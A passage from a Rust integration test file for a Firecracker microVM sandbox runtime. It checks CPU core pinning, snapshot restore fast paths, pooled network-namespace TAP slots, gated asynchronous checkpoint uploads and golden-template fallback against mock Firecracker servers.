        entries.push((core as usize, 0, core));
        entries.push((core as usize + 8, 0, core));
    }
    let topology = HostCpuTopology::from_entries(&entries);

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.uffd_lazy_memory = false;
    config.profiles = catalog;
    // Disable OS sched_setaffinity(2) in this synthetic 8-core test so it runs
    // deterministically on smaller Linux CI runners (e.g. 4-CPU GitHub runners).
    let mut runtime = FirecrackerRuntime::new(config)
        .with_cpu_topology(topology)
        .with_os_cpu_affinity(false);
    assert_eq!(runtime.free_physical_cores(), 8);

    let spec4 = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 4,
        memory_mib: 8192,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // 1. Launch first pinned `ci-c4-phys` sandbox.
    let sb1 = SandboxId::new("c4-phys-1").expect("sb1");
    let sb1_dir = root.join("state/sandboxes/c4-phys-1");
    let (srv1, rx1) = spawn_mock_fc_server(
        sb1_dir.join("firecracker.sock"),
        sb1_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let phys_policy_1 = SandboxPolicy {
        profile: Some("ci-c4-phys".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb1, &spec4, &phys_policy_1)
        .expect("launch c4-phys-1");
    srv1.join().expect("srv1 exit");
    let reqs1: HashMap<String, serde_json::Value> =
        rx1.recv().expect("reqs1").into_iter().collect();
    assert_eq!(
        reqs1["PUT /machine-config HTTP/1.1"]["smt"], false,
        "pin_physical_cores=true must force guest smt=false (tpc=1)"
    );
    assert_eq!(reqs1["PUT /machine-config HTTP/1.1"]["huge_pages"], "2M");
    assert_eq!(runtime.pinned_cpus(&sb1), Some(&[0, 1, 2, 3][..]));
    assert_eq!(runtime.free_physical_cores(), 4);

    // 2. Launch second concurrent pinned `ci-c4-phys` sandbox; must receive disjoint cores [4..7].
    let sb2 = SandboxId::new("c4-phys-2").expect("sb2");
    let sb2_dir = root.join("state/sandboxes/c4-phys-2");
    let (srv2, _rx2) = spawn_mock_fc_server(
        sb2_dir.join("firecracker.sock"),
        sb2_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let phys_policy_2 = SandboxPolicy {
        profile: Some("ci-c4-phys".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb2, &spec4, &phys_policy_2)
        .expect("launch c4-phys-2");
    srv2.join().expect("srv2 exit");
    assert_eq!(runtime.pinned_cpus(&sb2), Some(&[4, 5, 6, 7][..]));
    assert_eq!(runtime.free_physical_cores(), 0);

    // 3. Destroy sb1: cores [0..3] are immediately returned via RAII Drop.
    runtime.destroy(&sb1).expect("destroy c4-phys-1");
    assert_eq!(runtime.free_physical_cores(), 4);

    runtime.destroy(&sb2).expect("destroy c4-phys-2");
    assert_eq!(runtime.free_physical_cores(), 8);

    // 4. Zero-regression check: `default` profile stays unpinned.
    let sb_def = SandboxId::new("default-sync-1").expect("sb_def");
    let sb_def_dir = root.join("state/sandboxes/default-sync-1");
    let (srv3, _rx3) = spawn_mock_fc_server(
        sb_def_dir.join("firecracker.sock"),
        sb_def_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let def_policy = SandboxPolicy {
        profile: Some("default".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb_def, &spec4, &def_policy)
        .expect("launch default");
    srv3.join().expect("srv3 exit");
    assert_eq!(runtime.pinned_cpus(&sb_def), None);
    assert_eq!(runtime.free_physical_cores(), 8);
    runtime.destroy(&sb_def).expect("destroy default");

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn local_single_layer_restore_uses_readonly_file_fastpath_even_with_uffd_enabled() {
    let root = unique_temp_dir("local-file-fastpath");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"kernel").expect("write kernel");
    fs::write(&rootfs, vec![0x5A_u8; 32 * 1024]).expect("write rootfs");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    // Even with UFFD lazy memory enabled, a local single-layer (0 incremental layers)
    // snapshot must bypass userspace UFFD and use Firecracker's zero-copy read-only
    // File (`O_RDONLY + MAP_PRIVATE`) backend for zero userspace page-fault overhead.
    config.uffd_lazy_memory = true;
    let mut runtime = FirecrackerRuntime::new(config);

    let base_blob = runtime.storage().put_file(&rootfs).expect("import base");
    let seed = runtime
        .storage()
        .create_writable_layer("parent-fp", &base_blob.digest)
        .expect("seed writable");
    let vmstate = root.join("parent.vmstate");
    let mem = root.join("parent.mem");
    fs::write(&vmstate, b"vmstate-fastpath").expect("write vmstate");
    fs::write(&mem, vec![0x3C_u8; 8 * PAGE]).expect("write mem");
    runtime
        .storage()
        .commit_checkpoint(
            "parent-fp",
            "cp-fastpath",
            &base_blob.digest,
            &seed.path,
            &vmstate,
            &mem,
        )
        .expect("commit full checkpoint");
    runtime.storage().unpin_owner("parent-fp").expect("unpin");

    let child_id = SandboxId::new("child-fp").expect("valid id");
    let child_dir = root.join("state/sandboxes/child-fp");
    let (srv, rx) = spawn_mock_fc_server(
        child_dir.join("firecracker.sock"),
        child_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime
        .restore_from(&child_id, "parent-fp", &CheckpointRef::new("cp-fastpath"))
        .expect("fork child-fp");
    srv.join().expect("server exit");
    let load_req = &rx.recv().expect("fc reqs")[0].1;

    assert_eq!(
        load_req["mem_backend"]["backend_type"].as_str(),
        Some("File"),
        "local 0-layer restore should use File (MAP_PRIVATE) fast path, got {load_req}"
    );
    let backend_path = PathBuf::from(
        load_req["mem_backend"]["backend_path"]
            .as_str()
            .expect("backend_path"),
    );
    assert!(
        backend_path.starts_with(runtime.storage().root().join("objects")),
        "backend_path must point to pinned immutable CAS object, got {}",
        backend_path.display()
    );
    let snapshot_path = PathBuf::from(load_req["snapshot_path"].as_str().expect("snapshot_path"));
    assert!(
        snapshot_path.starts_with(runtime.storage().root().join("objects")),
        "snapshot_path must point to pinned immutable CAS object, got {}",
        snapshot_path.display()
    );
    assert!(
        runtime.uffd_stats(&child_id).is_none(),
        "no userspace UFFD server should spawn for local single-layer snapshot"
    );

    runtime.destroy(&child_id).expect("destroy child-fp");
    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn adr013_netns_tap_slot_pool_zero_rebind_and_multi_shard_reuse_oracle() {
    use mabox_control::{NetworkMode, NetworkPolicy};
    use mabox_node::{
        HOST_NFT_TABLE, NETNS_GUEST_IP, NETNS_GUEST_MAC, NETNS_TAP_GATEWAY_IP, NETNS_TAP_NAME,
        TapBackendKind, TapPoolConfig,
    };

    let root = unique_temp_dir("netns-tap-pool");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"kernel").expect("write kernel");
    fs::write(&rootfs, vec![0x44_u8; 32 * 1024]).expect("write rootfs");

    let state_dir = root.join("state");
    let mut cfg = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &state_dir);
    cfg.tap_network.enabled = true;
    cfg.tap_network.backend = TapBackendKind::DryRun;
    cfg.tap_network.pool = TapPoolConfig {
        enabled: true,
        use_netns: true,
        new_slots_target: 4,
        reused_slots_capacity: 8,
        return_delay_ms: 60,
        teardown_workers: 2,
    };

    // Two worker shards sharing one LayerStore and one pre-allocated TapSlotPool.
    let mut shard0 = FirecrackerRuntime::new(cfg.clone());
    let shared_pool = shard0
        .shared_tap_pool()
        .expect("TapSlotPool must be active when tap_network.enabled && pool.enabled");
    assert!(
        shared_pool.wait_until_new_pool_ready(4, Duration::from_secs(3)),
        "pool should pre-warm 4 fresh slots"
    );
    let mut shard1 = FirecrackerRuntime::new_with_shared_storage_and_tap_pool(
        cfg,
        shard0.storage().clone(),
        Some(shared_pool.clone()),
    );

    let tap_policy = SandboxPolicy {
        network: NetworkPolicy {
            mode: NetworkMode::Tap,
            ..NetworkPolicy::default()
        },
        ..SandboxPolicy::default()
    };
    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 128,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };

    // 1) Launch sb-pool-1 on shard 0 -> gets constant in-guest IP/gateway/MAC inside its netns!
    let sb1 = SandboxId::new("sb-pool-1").expect("valid id");
    let sb1_dir = state_dir.join("sandboxes").join("sb-pool-1");
    let fc1_sock = sb1_dir.join("firecracker.sock");
    let fc1_pid = sb1_dir.join("firecracker.pid");
    let (tx1, rx1) = mpsc::channel();
    let fc1_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !fc1_pid.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for sb1 pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&fc1_sock).expect("bind fc1");
        let (stream, _) = listener.accept().expect("accept fc1");
        let mut reader = BufReader::new(stream);
        let mut reqs = Vec::new();
        while let Some((req_line, body)) = read_http_request(&mut reader) {
            let parsed = serde_json::from_slice::<serde_json::Value>(&body).unwrap_or_default();
            if req_line.starts_with("PUT /snapshot/create ") {
                let snap = parsed["snapshot_path"].as_str().expect("snapshot_path");
                let mem = parsed["mem_file_path"].as_str().expect("mem_file_path");
                fs::write(snap, b"pool-vmstate").expect("write snap");
                fs::write(mem, vec![0x22_u8; 4 * PAGE]).expect("write mem");
            }
            reqs.push((req_line.clone(), parsed));
            reader
                .get_mut()
                .write_all(b"HTTP/1.1 204 No Content\r\n\r\n")
                .expect("write 204");
            if req_line.starts_with("PUT /snapshot/create ") {
                break;
            }
        }
        let _ = tx1.send(reqs);
    });

    shard0
        .launch_with_policy(&sb1, &spec, &tap_policy)
        .expect("launch sb1");
    let att1 = shard0.tap_attachment(&sb1).expect("sb1 tap").clone();
    assert!(
        att1.netns_name
            .as_deref()
            .is_some_and(|n| n.starts_with("mbx_ns_"))
    );
    assert_eq!(att1.tap_name, NETNS_TAP_NAME);
    assert_eq!(att1.nft_table, HOST_NFT_TABLE);
    assert_eq!(att1.effective_guest_ip(), NETNS_GUEST_IP);
    assert_eq!(att1.effective_guest_gateway(), NETNS_TAP_GATEWAY_IP);
    assert_eq!(att1.guest_mac, NETNS_GUEST_MAC);
    assert!(!att1.needs_guest_rebind());

    shard0.pause(&sb1).expect("pause sb1");
    let cp = CheckpointRef::new("cp-pool");
    shard0.snapshot(&sb1, &cp).expect("snapshot sb1");
    fc1_srv.join().expect("fc1 server");
    let fc1_reqs = rx1.recv().expect("fc1 reqs");
    let boot_req = fc1_reqs
        .iter()
        .find(|(line, _)| line.starts_with("PUT /boot-source "))
        .expect("boot-source");
    assert!(
        boot_req.1["boot_args"]
            .as_str()
            .unwrap_or_default()
            .contains("mabox.net=169.254.0.21/30:169.254.0.22:1.1.1.1,8.8.8.8:1500"),
        "boot args must carry constant in-netns guest IP/gateway"
    );
    let nic_req = fc1_reqs
        .iter()
        .find(|(line, _)| line.starts_with("PUT /network-interfaces/eth0 "))
        .expect("eth0 nic");
    assert_eq!(nic_req.1["host_dev_name"], NETNS_TAP_NAME);
    assert_eq!(nic_req.1["guest_mac"], NETNS_GUEST_MAC);

    // 2) Fork/restore sb-pool-fork on shard 1 -> gets a DIFFERENT netns & external IP
    //    but IDENTICAL in-guest IP/gateway/MAC & `tap0` override (zero guest rebind!).
    let sb_fork = SandboxId::new("sb-pool-fork").expect("valid id");
    let fork_dir = state_dir.join("sandboxes").join("sb-pool-fork");
    let (fork_srv, fork_rx) = spawn_mock_fc_server(
        fork_dir.join("firecracker.sock"),
        fork_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    shard1
        .restore_from_with_policy(&sb_fork, "sb-pool-1", &cp, &tap_policy)
        .expect("restore fork on shard 1");
    fork_srv.join().expect("fork fc server");
    let fork_reqs = fork_rx.recv().expect("fork reqs");
    assert_eq!(
        fork_reqs[0].1["network_overrides"][0]["host_dev_name"].as_str(),
        Some(NETNS_TAP_NAME)
    );
    let att_fork = shard1.tap_attachment(&sb_fork).expect("fork tap").clone();
    assert_ne!(att_fork.slot, att1.slot);
    assert_ne!(att_fork.netns_name, att1.netns_name);
    assert_ne!(att_fork.guest_ip, att1.guest_ip);
    assert_eq!(att_fork.effective_guest_ip(), att1.effective_guest_ip());
    assert_eq!(att_fork.guest_mac, att1.guest_mac);
    assert!(!att_fork.needs_guest_rebind());

    // 3) Destroy sb-pool-1 -> async cooldown flushes conntrack & recycles slot into
    //    shared `reused_slots_pool` -> next launch reuses that exact cooled slot!
    shard0.destroy(&sb1).expect("destroy sb1");
    assert!(
        shared_pool.wait_until_cooling_drained(Duration::from_secs(3)),
        "released slot must finish cooldown and enter reused_slots_pool"
    );
    assert_eq!(shared_pool.stats().reused_ready, 1);
    assert_eq!(shared_pool.stats().conntrack_flushes, 1);

    let sb3 = SandboxId::new("sb-pool-3").expect("valid id");
    let sb3_dir = state_dir.join("sandboxes").join("sb-pool-3");
    let (sb3_srv, _sb3_rx) = spawn_mock_fc_server(
        sb3_dir.join("firecracker.sock"),
        sb3_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    shard1
        .launch_with_policy(&sb3, &spec, &tap_policy)
        .expect("launch sb3 on shard 1 reusing shard 0's cooled slot");
    sb3_srv.join().expect("sb3 fc server");
    let att3 = shard1.tap_attachment(&sb3).expect("sb3 tap").clone();
    assert_eq!(
        att3.slot, att1.slot,
        "shard 1 should immediately pop shard 0's cooled slot from shared reused_slots_pool"
    );
    assert_eq!(shared_pool.stats().total_acquired_from_reused, 1);
    assert_eq!(
        shared_pool.stats().firewall_mutations,
        0,
        "default-policy launches must perform zero nftables mutations on hot path"
    );

    shard1.destroy(&sb_fork).expect("destroy fork");
    shard1.destroy(&sb3).expect("destroy sb3");
    shared_pool.shutdown();
    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn adr013_async_checkpoint_upload_same_node_resume_cross_node_restore_and_drain_oracle() {
    use std::sync::{Arc, Condvar, Mutex};

    use mabox_node::SnapshotUploadOutcome;
    use mabox_storage::{
        ArtifactBackend, BlobRef, CheckpointManifest, FilesystemObjectStore, ObjectArtifactBackend,
    };

    /// Wraps a real filesystem-backed remote artifact store and gates `publish_manifest`
    /// behind an explicit release signal so tests deterministically observe the
    /// exact async window between local CAS commit and S3/GCS durability.
    #[derive(Debug)]
    struct GatedRemoteBackend {
        inner: ObjectArtifactBackend<FilesystemObjectStore>,
        gate: Arc<(Mutex<bool>, Condvar)>,
    }

    impl ArtifactBackend for GatedRemoteBackend {
        fn publish_blob(
            &self,
            digest: &mabox_storage::Digest,
            source: &Path,
        ) -> Result<BlobRef, StorageError> {
            self.inner.publish_blob(digest, source)
        }

        fn fetch_blob(
            &self,
            digest: &mabox_storage::Digest,
            destination: &Path,
        ) -> Result<BlobRef, StorageError> {
            self.inner.fetch_blob(digest, destination)
        }

        fn publish_manifest(&self, manifest: &CheckpointManifest) -> Result<(), StorageError> {
            let (lock, cv) = &*self.gate;
            let mut released = lock.lock().expect("gate lock");
            while !*released {
                released = cv.wait(released).expect("gate wait");
            }
            drop(released);
            self.inner.publish_manifest(manifest)
        }

        fn fetch_manifest(
            &self,
            sandbox_id: &str,
            checkpoint_id: &str,
        ) -> Result<CheckpointManifest, StorageError> {
            self.inner.fetch_manifest(sandbox_id, checkpoint_id)
        }

        fn list_blobs(&self) -> Result<Vec<BlobRef>, StorageError> {
            self.inner.list_blobs()
        }

        fn list_manifests(&self) -> Result<Vec<CheckpointManifest>, StorageError> {
            self.inner.list_manifests()
        }

        fn remove_blob(&self, digest: &mabox_storage::Digest) -> Result<(), StorageError> {
            self.inner.remove_blob(digest)
        }

        fn remove_manifest(
            &self,
            sandbox_id: &str,
            checkpoint_id: &str,
        ) -> Result<(), StorageError> {
            self.inner.remove_manifest(sandbox_id, checkpoint_id)
        }
    }

    let root = unique_temp_dir("async-cp-upload");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"kernel-image").expect("write kernel");
    fs::write(&rootfs, vec![0x42_u8; 64 * 1024]).expect("write rootfs");

    let remote_dir = root.join("remote-s3");
    let gate = Arc::new((Mutex::new(false), Condvar::new()));
    let backend: Arc<dyn ArtifactBackend> = Arc::new(GatedRemoteBackend {
        inner: ObjectArtifactBackend::new(FilesystemObjectStore::new(&remote_dir)),
        gate: Arc::clone(&gate),
    });

    let state_a = root.join("node-a");
    let mut cfg_a = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &state_a);
    cfg_a.evict_on_pause = true;
    cfg_a.async_checkpoint_upload = true;
    cfg_a.snapshot_upload_concurrency = 2;
    let mut runtime_a = FirecrackerRuntime::new_with_backend(cfg_a, Arc::clone(&backend));

    let uploader = runtime_a
        .shared_upload_manager()
        .expect("async upload manager must be active for remote backend");
    let outcomes: Arc<Mutex<Vec<SnapshotUploadOutcome>>> = Arc::new(Mutex::new(Vec::new()));
    let outcomes_cb = Arc::clone(&outcomes);
    uploader.set_callback(move |outcome| {
        outcomes_cb.lock().expect("outcomes lock").push(outcome);
    });

    let sb_id = SandboxId::new("sb-async").expect("valid id");
    let sb_dir = state_a.join("sandboxes").join("sb-async");
    let fc_sock = sb_dir.join("firecracker.sock");
    let fc_pid = sb_dir.join("firecracker.pid");

    let fc_srv = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !fc_pid.is_file() {
            assert!(Instant::now() < deadline, "timed out waiting for pid");
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&fc_sock).expect("bind fc sock");
        let (stream, _) = listener.accept().expect("accept fc");
        let mut reader = BufReader::new(stream);
        while let Some((req_line, body)) = read_http_request(&mut reader) {
            if req_line.starts_with("PUT /snapshot/create ") {
                let payload: serde_json::Value =
                    serde_json::from_slice(&body).expect("snapshot json");
                let snap = payload["snapshot_path"].as_str().expect("snapshot_path");
                let mem = payload["mem_file_path"].as_str().expect("mem_file_path");
                fs::write(snap, b"async-vmstate-bytes").expect("write snap");
                fs::write(mem, vec![0x77_u8; 8 * PAGE]).expect("write mem");
            }
            reader
                .get_mut()
                .write_all(b"HTTP/1.1 204 No Content\r\n\r\n")
                .expect("write 204");
            if req_line.starts_with("PUT /snapshot/create ") {
                break;
            }
        }
    });

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 128,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    runtime_a
        .launch_with_policy(&sb_id, &spec, &SandboxPolicy::default())
        .expect("launch sb-async");
    runtime_a.pause(&sb_id).expect("pause sb-async");

    // 1) Pause snapshot MUST return immediately while remote S3 gate is CLOSED,
    //    evict host VM RAM, mark upload pending, and persist a durable WAL entry.
    let cp = CheckpointRef::new("cp-async");
    runtime_a
        .snapshot(&sb_id, &cp)
        .expect("async local snapshot commit should not block on gated remote backend");
    fc_srv.join().expect("fc mock exited");

    assert!(
        runtime_a.take_last_checkpoint_upload_pending(&sb_id),
        "runtime must signal pending remote upload for control-plane hard-affinity"
    );
    assert!(
        uploader.is_pending("sb-async", "cp-async"),
        "upload manager must track cp-async as active while remote gate is closed"
    );
    assert!(
        !runtime_a
            .storage()
            .list_pending_remote_uploads()
            .expect("list wal")
            .is_empty(),
        "durable WAL entry must exist on disk until remote upload completes"
    );

    // 2) Same-node resume/fork succeeds immediately from local pinned CAS while S3 upload is pending,
    //    whereas a cold peer node cannot fetch from remote yet.
    let same_node_clone = SandboxId::new("sb-async-local").expect("valid id");
    let clone_dir = state_a.join("sandboxes").join("sb-async-local");
    let (clone_srv, _clone_rx) = spawn_mock_fc_server(
        clone_dir.join("firecracker.sock"),
        clone_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime_a
        .restore_from(&same_node_clone, "sb-async", &cp)
        .expect("same-node restore must work immediately from local CAS while uploading");
    clone_srv.join().expect("clone server exited");
    runtime_a
        .destroy(&same_node_clone)
        .expect("destroy same-node clone");

    let state_b = root.join("node-b");
    let cfg_b = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &state_b);
    let mut runtime_b = FirecrackerRuntime::new_with_backend(cfg_b, Arc::clone(&backend));
    assert!(
        runtime_b
            .storage()
            .load_checkpoint("sb-async", "cp-async")
            .is_err(),
        "cold peer node must NOT see checkpoint remotely before gate releases"
    );

    // 3) Release remote upload gate -> wait_for_pending_uploads drains cleanly,
    //    emits Durable callback, removes WAL, and cold peer node restores cleanly!
    {
        let (lock, cv) = &*gate;
        *lock.lock().expect("gate lock") = true;
        cv.notify_all();
    }
    runtime_a
        .wait_for_pending_uploads(Duration::from_secs(5))
        .expect("drain pending uploads");
    assert!(!uploader.is_pending("sb-async", "cp-async"));
    assert!(
        runtime_a
            .storage()
            .list_pending_remote_uploads()
            .expect("list wal after drain")
            .is_empty(),
        "WAL must be cleared after remote durability confirmation"
    );
    let emitted = outcomes.lock().expect("outcomes lock").clone();
    assert_eq!(
        emitted,
        vec![SnapshotUploadOutcome::Durable {
            sandbox_id: "sb-async".to_owned(),
            checkpoint_id: "cp-async".to_owned(),
        }]
    );

    let peer_sb = SandboxId::new("sb-async-peer").expect("valid id");
    let peer_dir = state_b.join("sandboxes").join("sb-async-peer");
    let (peer_srv, _peer_rx) = spawn_mock_fc_server(
        peer_dir.join("firecracker.sock"),
        peer_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime_b
        .restore_from(&peer_sb, "sb-async", &cp)
        .expect("cold peer node must restore cleanly after remote durability");
    peer_srv.join().expect("peer server exited");
    runtime_b.destroy(&peer_sb).expect("destroy peer sb");
    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn adr013_template_golden_snapshot_fastboot_shape_l0_l1_tier_and_tap_fallback_oracle() {
    use mabox_control::{NetworkMode, NetworkPolicy};
    use mabox_node::TapBackendKind;

    let root = unique_temp_dir("tmpl-golden-fastboot");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("dev-rootfs.ext4");
    fs::write(&kernel, b"linux-6.1-kernel").expect("write kernel");
    fs::write(&rootfs, vec![0x33_u8; 64 * 1024]).expect("write rootfs");

    let state_dir = root.join("state");
    let mut cfg_l0 = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &state_dir);
    cfg_l0.host_virtualization_tier = Some("l0".to_owned());
    cfg_l0.tap_network.enabled = true;
    cfg_l0.tap_network.backend = TapBackendKind::DryRun;
    let mut rt_l0 = FirecrackerRuntime::new(cfg_l0.clone());

    // Commit a golden template snapshot stamped with L0 tier, (1 vCPU, 256 MiB), and TAP=true.
    let base_blob = rt_l0.storage().put_file(&rootfs).expect("put base");
    let seed = rt_l0
        .storage()
        .create_writable_layer("tmpl-dev-v1", &base_blob.digest)
        .expect("seed writable");
    let vmstate = root.join("tmpl.vmstate");
    let mem = root.join("tmpl.mem");
    fs::write(&vmstate, b"golden-dev-vmstate").expect("write vmstate");
    fs::write(&mem, vec![0x55_u8; 4 * PAGE]).expect("write mem");
    rt_l0
        .storage()
        .commit_checkpoint(
            "tmpl-dev-v1",
            "golden-v1",
            &base_blob.digest,
            &seed.path,
            &vmstate,
            &mem,
        )
        .expect("commit golden");
    let stamped_compat = rt_l0
        .host_runtime_compat()
        .with_vm_shape(Some(1), Some(256), Some(true));
    rt_l0
        .storage()
        .stamp_checkpoint_compat("tmpl-dev-v1", "golden-v1", stamped_compat)
        .expect("stamp compat");
    rt_l0.storage().unpin_owner("tmpl-dev-v1").expect("unpin");

    let golden_ref = GoldenSnapshotRef {
        source_sandbox: "tmpl-dev-v1".to_owned(),
        checkpoint_id: "golden-v1".to_owned(),
        working_set: None,
    };
    let matching_spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let tap_template_policy = SandboxPolicy {
        template: Some("dev".to_owned()),
        template_snapshot: Some(golden_ref.clone()),
        network: NetworkPolicy {
            mode: NetworkMode::Tap,
            ..NetworkPolicy::default()
        },
        ..SandboxPolicy::default()
    };

    // 1) Matching (1 vCPU, 256 MiB, L0, TAP=true) -> takes sub-50ms golden snapshot fast path!
    let sb_hit = SandboxId::new("sb-golden-hit").expect("id");
    let hit_dir = state_dir.join("sandboxes").join("sb-golden-hit");
    let (hit_srv, hit_rx) = spawn_mock_fc_server(
        hit_dir.join("firecracker.sock"),
        hit_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    rt_l0
        .launch_with_policy(&sb_hit, &matching_spec, &tap_template_policy)
        .expect("matching template launch must take golden fast path");
    hit_srv.join().expect("hit server");
    let hit_reqs = hit_rx.recv().expect("hit reqs");
    assert!(
        hit_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "matching TAP template launch must use PUT /snapshot/load fast path, got {hit_reqs:?}"
    );
    assert!(
        !hit_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "golden fast path must NOT cold-boot kernel"
    );
    rt_l0.destroy(&sb_hit).expect("destroy hit");

    // 2) Shape mismatch (2 vCPU / 512 MiB vs baked 1 vCPU / 256 MiB) -> clean cold-boot fallback!
    let mut larger_spec = matching_spec.clone();
    larger_spec.vcpu_count = 2;
    larger_spec.memory_mib = 512;
    let sb_shape = SandboxId::new("sb-shape-fallback").expect("id");
    let shape_dir = state_dir.join("sandboxes").join("sb-shape-fallback");
    let (shape_srv, shape_rx) = spawn_mock_fc_server(
        shape_dir.join("firecracker.sock"),
        shape_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    rt_l0
        .launch_with_policy(&sb_shape, &larger_spec, &tap_template_policy)
        .expect("shape mismatch must cleanly fall back to cold boot");
    shape_srv.join().expect("shape server");
    let shape_reqs = shape_rx.recv().expect("shape reqs");
    assert!(
        shape_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "shape mismatch must cold-boot instead of loading mismatched golden snapshot"
    );
    rt_l0.destroy(&sb_shape).expect("destroy shape");

    // 3) TAP parity mismatch (airgapped sandbox vs TAP-baked golden) -> clean cold-boot fallback!
    let airgapped_policy = SandboxPolicy {
        template: Some("dev".to_owned()),
        template_snapshot: Some(golden_ref),
        ..SandboxPolicy::default()
    };
    let sb_tap_miss = SandboxId::new("sb-tap-fallback").expect("id");
    let tap_miss_dir = state_dir.join("sandboxes").join("sb-tap-fallback");
    let (tap_srv, tap_rx) = spawn_mock_fc_server(
        tap_miss_dir.join("firecracker.sock"),
        tap_miss_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    rt_l0
        .launch_with_policy(&sb_tap_miss, &matching_spec, &airgapped_policy)
        .expect("TAP mismatch must cleanly fall back to cold boot");
    tap_srv.join().expect("tap miss server");
    let tap_reqs = tap_rx.recv().expect("tap reqs");
    assert!(
        tap_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "airgapped sandbox must cold-boot rather than loading TAP-baked golden snapshot"
    );
    rt_l0.destroy(&sb_tap_miss).expect("destroy tap miss");

    // 4) Virtualization tier mismatch (L1 nested KVM host loading L0 bare-metal golden) ->
    //    clean cold-boot fallback with zero KVM MSR crash!
    let mut cfg_l1 = cfg_l0;
    cfg_l1.host_virtualization_tier = Some("l1".to_owned());
    let mut rt_l1 = FirecrackerRuntime::new(cfg_l1);
    let sb_l1 = SandboxId::new("sb-l1-fallback").expect("id");
    let l1_dir = state_dir.join("sandboxes").join("sb-l1-fallback");
    let (l1_srv, l1_rx) = spawn_mock_fc_server(
        l1_dir.join("firecracker.sock"),
        l1_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    rt_l1
        .launch_with_policy(&sb_l1, &matching_spec, &tap_template_policy)
        .expect("L1 host must cleanly fall back to cold boot for L0-baked golden snapshot");
    l1_srv.join().expect("l1 server");
    let l1_reqs = l1_rx.recv().expect("l1 reqs");
    assert!(
        l1_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "L0/L1 virtualization tier mismatch must cold-boot safely"
    );
    rt_l1.destroy(&sb_l1).expect("destroy l1");
    if let Some(pool) = rt_l0.shared_tap_pool() {
        pool.shutdown();
    }
    if let Some(pool) = rt_l1.shared_tap_pool() {
        pool.shutdown();
    }
    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn remote_cas_template_prewarm_and_persistent_protection_oracle() {
    use mabox_storage::{
        ArtifactBackend, CompressedObjectStore, FilesystemObjectStore, LayerStore,
        LayerStoreConfig, ObjectArtifactBackend,
    };
    use std::sync::Arc;

    let root = unique_temp_dir("prewarm-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    fs::write(&kernel, b"vmlinux-oracle").expect("write kernel");

    let remote_dir = root.join("remote-cas");
    let node1_dir = root.join("node-1-storage");
    let node2_state = root.join("node-2-state");
    let node2_storage_root = node2_state.join("storage");
    let compressed = CompressedObjectStore::with_defaults(FilesystemObjectStore::new(&remote_dir));
    let backend: Arc<dyn ArtifactBackend> = Arc::new(ObjectArtifactBackend::new(compressed));

    // Node 1 builds a template rootfs + Golden Snapshot and publishes compact chunked memory to remote CAS.
    let store1 = LayerStore::with_backend(
